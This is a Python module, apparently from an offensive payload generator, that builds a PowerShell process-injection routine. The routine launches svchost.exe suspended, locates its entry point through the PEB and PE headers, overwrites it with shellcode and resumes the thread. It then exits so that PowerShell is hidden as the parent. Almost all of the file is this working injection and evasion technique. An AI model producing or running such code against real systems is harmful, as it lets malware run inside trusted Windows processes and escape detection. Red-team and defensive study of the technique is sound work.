from string import Template

class processstomp:
    def __init__(self, arguments):
        self.target = 'C:\\\\windows\\\\system32\\\\svchost.exe'
        if 'target' in arguments:
            self.target = arguments['target'].replace('\\','\\\\')

    def imports(self) -> list[str]:
        return []

    def compilerOptions(self) -> list[str]:
        return []
    
    def codeblocks(self) -> str:
        return ''

    def template(self) -> str:
        return Template("""
    {transformers}

    $startupInformationType =  $assemblies | Get-Type 'System.dll' 'Microsoft.Win32.NativeMethods+STARTUPINFO'
    $processInformationType =  $assemblies | Get-Type 'System.dll' 'Microsoft.Win32.SafeNativeMethods+PROCESS_INFORMATION'
    # Instantiate the required structures for CreateProcess and use them to launch svchost.exe
    $startupInformation = $startupInformationType.GetConstructors().Invoke($null)
    $processInformation = $processInformationType.GetConstructors().Invoke($null)
    $CreateProcess = $nativeMethodsType.GetMethod("CreateProcess")
    $cmd = [System.Text.StringBuilder]::new("$target")
    $result = $CreateProcess.Invoke($null, @($null, $cmd, $null, $null, $false, 0x4, [IntPtr]::Zero, $null, $startupInformation, $processInformation))

    # Obtain the required handles from the PROCESS_INFORMATION structure
    $hThread = $processInformation.hThread
    $hProcess = $processInformation.hProcess

    # Create a buffer to hold the PROCESS_BASIC_INFORMATION structure and call ZwQueryInformationProcess
    $processBasicInformation = [System.Byte[]]::CreateInstance([System.Byte], 48)
    $result = {ZwQueryInformationProcess}($hProcess, 0, $processBasicInformation, $processBasicInformation.Length, 0)

    # Locate the image base address. The address of the PEB is the second element within the PROCESS_BASIC_INFORMATION
    # structure (e.g. offset 0x08 within the $processBasicInformation buffer on x64). Within the PEB, the base image
    # addr is located at offset 0x10.
    $imageBaseAddrPEB = ([IntPtr]::new([BitConverter]::ToUInt64($processBasicInformation, 0x08) + 0x10))

    # Use ReadProcessMemory to read the required part of the PEB. We allocate already a buffer for 0x200
    # bytes that we will use later on. From the PEB we actually only need 0x08 bytes, as $imageBaseAddrPEB
    # already points to the correct memory location. We parse the obtained 0x08 bytes as Int64 and IntPtr.
    $memoryBuffer = [System.Byte[]]::CreateInstance([System.Byte], 0x200)
    $result = {ReadProcessMemory}($hProcess, $imageBaseAddrPEB, $memoryBuffer, 0x08, 0)

    $imageBaseAddr = [BitConverter]::ToInt64($memoryBuffer, 0)
    $imageBaseAddrPointer = [IntPtr]::new($imageBaseAddr)

    # Now that we have the base address, we can read the first 0x200 bytes to obtain the PE file format header.
    # The offset of the PE header is at 0x3c within the PE file format header. Within the PE header, the relative
    # entry point address can be found at an offset of 0x28. We combine this with the $imageBaseAddr and have finally
    # found the non relative entry point address.
    $result = {ReadProcessMemory}($hProcess, $imageBaseAddrPointer, $memoryBuffer, $memoryBuffer.Length, 0)

    $peOffset = [BitConverter]::ToUInt32($memoryBuffer, 0x3c)                               # PE header offset
    $entryPointAddrRelative = [BitConverter]::ToUInt32($memoryBuffer, $peOffset + 0x28)     # Relative entrypoint
    $entryPointAddr = [IntPtr]::new($imageBaseAddr + $entryPointAddrRelative)               # Absolute entrypoint

    # Overwrite the entrypoint with shellcode and resume the thread.
    $result = {WriteProcessMemory}($hProcess, $entryPointAddr, $SHELLCODE, $SHELLCODE.Length, [IntPtr]::Zero)
    $result = {ResumeThread}($hThread)

    # Close powershell to remove it as the parent of svchost.exe
    exit
""").safe_substitute(target=self.target)